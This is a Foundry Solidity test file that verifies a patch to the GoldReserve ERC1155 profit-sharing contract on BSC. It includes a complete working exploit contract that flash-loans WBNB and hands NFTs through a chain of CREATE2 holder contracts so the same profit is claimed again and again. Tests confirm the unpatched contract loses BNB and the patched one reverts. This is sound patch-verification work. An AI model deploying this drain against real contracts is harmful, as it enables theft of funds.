// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for GoldReserve (BSC, Feb 2025).
//
// The fix (patch/fix.diff): GoldReserve overrides the ERC1155 `_update` hook. Before a
// mint or transfer it settles each party's already-earned profit into `settledProfit`;
// after the balances move it resets `claimedProfitPerAddress` to the new balance times
// `accumulatedProfitPerNFT`. claimProfit() pays the live delta plus `settledProfit`.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/GoldReserve.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-02-GoldReserve_exp --match-path test/GoldReserve_patch.sol -vv

interface IGoldReservePatch {
    function mintPrice() external view returns (uint256);
    function accumulatedProfitPerNFT() external view returns (uint256);
    function circulatingSupply() external view returns (uint256);
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function depositProfit() external payable;
    function mint(uint256 id, uint256 amount) external payable;
    function claimProfit() external;
    function safeTransferFrom(address from, address to, uint256 id, uint256 value, bytes calldata data) external;
}

interface IPancakeV3FlashPool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IWBNBToken {
    function withdraw(uint256 wad) external;
    function deposit() external payable;
    function transfer(address dst, uint256 wad) external returns (bool);
}

address constant GOLD_RESERVE = 0x7c77576a2b48504EBD9fF0810D799651f68742d3;
address constant FLASH_POOL = 0x172fcD41E0913e95784454622d1c3724f546f849;
address constant WBNB_ADDR = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

/// The attack from test/GoldReserve_exp.sol as a standalone contract (the same contract
/// the EVM Playground deploys): each holder is a small contract created with CREATE2
/// instead of a pranked EOA, so it runs unchanged against both versions.
contract GoldReserveDrain {
    IGoldReservePatch private constant goldReserve = IGoldReservePatch(GOLD_RESERVE);
    uint256 private flashAmount;

    function run() external {
        flashAmount = 120 ether;
        IPancakeV3FlashPool(FLASH_POOL).flash(address(this), 0, flashAmount, "");
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata) external {
        require(msg.sender == FLASH_POOL, "pool only");
        uint256 nftId = 10;
        uint256 nftAmount = 8;

        IWBNBToken(WBNB_ADDR).withdraw(flashAmount);
        uint256 mintCost = goldReserve.mintPrice() * nftAmount;
        goldReserve.depositProfit{value: flashAmount - mintCost}();
        address holder = _holder(0);
        payable(holder).transfer(mintCost);
        Holder(payable(holder)).mint(mintCost, nftId, nftAmount);

        _claimAndSweep(holder);
        for (uint256 i = 0; i < 21; i++) {
            address nextHolder = _holder(i + 1);
            Holder(payable(holder)).transferAll(nftId, nftAmount, nextHolder);
            _claimAndSweep(nextHolder);
            holder = nextHolder;
        }

        address finalHolder = _holder(100);
        Holder(payable(holder)).transferAll(nftId, 1, finalHolder);
        _claimAndSweep(finalHolder);

        uint256 repayAmount = flashAmount + fee1;
        IWBNBToken(WBNB_ADDR).deposit{value: repayAmount}();
        IWBNBToken(WBNB_ADDR).transfer(FLASH_POOL, repayAmount);
    }

    function _holder(uint256 index) private returns (address addr) {
        bytes32 salt = keccak256(abi.encodePacked("GoldReserve holder", index));
        addr = address(new Holder{salt: salt}());
    }

    function _claimAndSweep(address holder) private {
        Holder(payable(holder)).claim();
        uint256 claimed = holder.balance;
        if (claimed > 0) Holder(payable(holder)).sweep(address(this), claimed);
    }

    receive() external payable {}
}

contract Holder {
    IGoldReservePatch private constant goldReserve = IGoldReservePatch(GOLD_RESERVE);

    function mint(uint256 mintCost, uint256 id, uint256 amount) external {
        goldReserve.mint{value: mintCost}(id, amount);
    }

    function claim() external {
        goldReserve.claimProfit();
    }

    function transferAll(uint256 id, uint256 amount, address to) external {
        goldReserve.safeTransferFrom(address(this), to, id, amount, "");
    }

    function sweep(address to, uint256 amount) external {
        (bool success,) = payable(to).call{value: amount}("");
        require(success, "sweep failed");
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155Received.selector;
    }

    receive() external payable {}
}

contract GoldReservePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7c77576a2b48504ebd9ff0810d799651f68742d3.hex";
    IGoldReservePatch constant gold = IGoldReservePatch(GOLD_RESERVE);
    bytes32 constant SALT = keccak256("GoldReserve_patch");
    uint256 constant ID = 10;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 46_278_330);
        vm.label(GOLD_RESERVE, "GoldReserve");
        vm.label(FLASH_POOL, "Pancake V3 WBNB Pool");
        vm.label(WBNB_ADDR, "WBNB");
    }

    function _applyPatch() internal {
        vm.etch(GOLD_RESERVE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployDrain() internal returns (GoldReserveDrain) {
        return new GoldReserveDrain{salt: SALT}();
    }

    function _mint(address who, uint256 amount) internal {
        uint256 cost = gold.mintPrice() * amount;
        vm.deal(who, who.balance + cost);
        vm.prank(who);
        gold.mint{value: cost}(ID, amount);
    }

    function _deposit(uint256 amount) internal {
        address depositor = makeAddr("depositor");
        vm.deal(depositor, amount);
        vm.prank(depositor);
        gold.depositProfit{value: amount}();
    }

    function _claim(address who) internal returns (uint256 paid) {
        uint256 before = who.balance;
        vm.prank(who);
        gold.claimProfit();
        paid = who.balance - before;
    }

    /// Control: the unpatched contract pays the same profit again at every fresh address.
    function test_vulnerable_exploitDrainsProfitPool() public {
        uint256 goldBefore = GOLD_RESERVE.balance;
        GoldReserveDrain drain = _deployDrain();
        drain.run();
        emit log_named_decimal_uint("vulnerable: attacker profit (BNB)", address(drain).balance, 18);
        emit log_named_decimal_uint("vulnerable: GoldReserve BNB before", goldBefore, 18);
        emit log_named_decimal_uint("vulnerable: GoldReserve BNB after", GOLD_RESERVE.balance, 18);
        assertGt(address(drain).balance, 12 ether, "vulnerable GoldReserve should be drained");
        assertLt(GOLD_RESERVE.balance + 12 ether, goldBefore, "GoldReserve lost its own BNB");
    }

    /// The patched contract: the same attack reverts on its first claim and nothing leaves GoldReserve.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 goldBefore = GOLD_RESERVE.balance;
        uint256 accBefore = gold.accumulatedProfitPerNFT();
        uint256 supplyBefore = gold.circulatingSupply();
        GoldReserveDrain drain = _deployDrain();

        vm.expectRevert(bytes("Nada a reclamar"));
        drain.run();

        emit log_named_decimal_uint("patched: attacker BNB", address(drain).balance, 18);
        emit log_named_decimal_uint("patched: GoldReserve BNB before", goldBefore, 18);
        emit log_named_decimal_uint("patched: GoldReserve BNB after", GOLD_RESERVE.balance, 18);
        assertEq(address(drain).balance, 0, "attacker gains nothing");
        assertEq(GOLD_RESERVE.balance, goldBefore, "GoldReserve keeps all its BNB");
        assertEq(gold.accumulatedProfitPerNFT(), accBefore, "no profit state changed");
        assertEq(gold.circulatingSupply(), supplyBefore, "no NFT minted");
    }

    /// Honest flow on the patched contract: a holder claims its exact share of profit
    /// deposited while it held the NFTs; after a transfer the recipient earns only profit
    /// deposited afterwards, and the same profit cannot be claimed a second time.
    function test_patched_claimsFollowTheNFTsWithoutDoubleCounting() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address carol = makeAddr("carol");

        _mint(alice, 2);
        vm.prank(alice);
        vm.expectRevert(bytes("Nada a reclamar"));
        gold.claimProfit(); // minted after all earlier deposits: nothing earned yet

        uint256 acc0 = gold.accumulatedProfitPerNFT();
        _deposit(10 ether);
        uint256 acc1 = gold.accumulatedProfitPerNFT();
        uint256 alicePaid = _claim(alice);
        assertEq(alicePaid, (2 * acc1) / 1e18 - (2 * acc0) / 1e18, "alice gets her 2-NFT share");
        assertGt(alicePaid, 0);

        vm.prank(alice);
        gold.safeTransferFrom(alice, carol, ID, 2, "");
        vm.prank(carol);
        vm.expectRevert(bytes("Nada a reclamar"));
        gold.claimProfit(); // the replay the exploit relied on

        vm.prank(alice);
        vm.expectRevert(bytes("Voce nao possui NFTs"));
        gold.claimProfit(); // alice sold everything and has nothing settled

        _deposit(5 ether);
        uint256 acc2 = gold.accumulatedProfitPerNFT();
        uint256 carolPaid = _claim(carol);
        assertEq(carolPaid, (2 * acc2) / 1e18 - (2 * acc1) / 1e18, "carol earns only the later deposit");
        emit log_named_decimal_uint("alice claimed (BNB)", alicePaid, 18);
        emit log_named_decimal_uint("carol claimed (BNB)", carolPaid, 18);
    }

    /// A holder who sells before claiming keeps the profit it earned; a self-transfer adds nothing.
    function test_patched_sellerKeepsUnclaimedProfit() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address carol = makeAddr("carol");

        _mint(alice, 4);
        uint256 acc0 = gold.accumulatedProfitPerNFT();
        _deposit(20 ether);
        uint256 acc1 = gold.accumulatedProfitPerNFT();
        uint256 earned = (4 * acc1) / 1e18 - (4 * acc0) / 1e18;

        vm.prank(alice);
        gold.safeTransferFrom(alice, alice, ID, 4, ""); // self-transfer must not double-count
        vm.prank(alice);
        gold.safeTransferFrom(alice, carol, ID, 3, "");

        assertEq(_claim(alice), earned, "alice is paid all 4 NFTs' earnings once");
        vm.prank(carol);
        vm.expectRevert(bytes("Nada a reclamar"));
        gold.claimProfit();
        vm.prank(alice);
        vm.expectRevert(bytes("Nada a reclamar"));
        gold.claimProfit();
        emit log_named_decimal_uint("alice earned and claimed after selling (BNB)", earned, 18);
    }
}
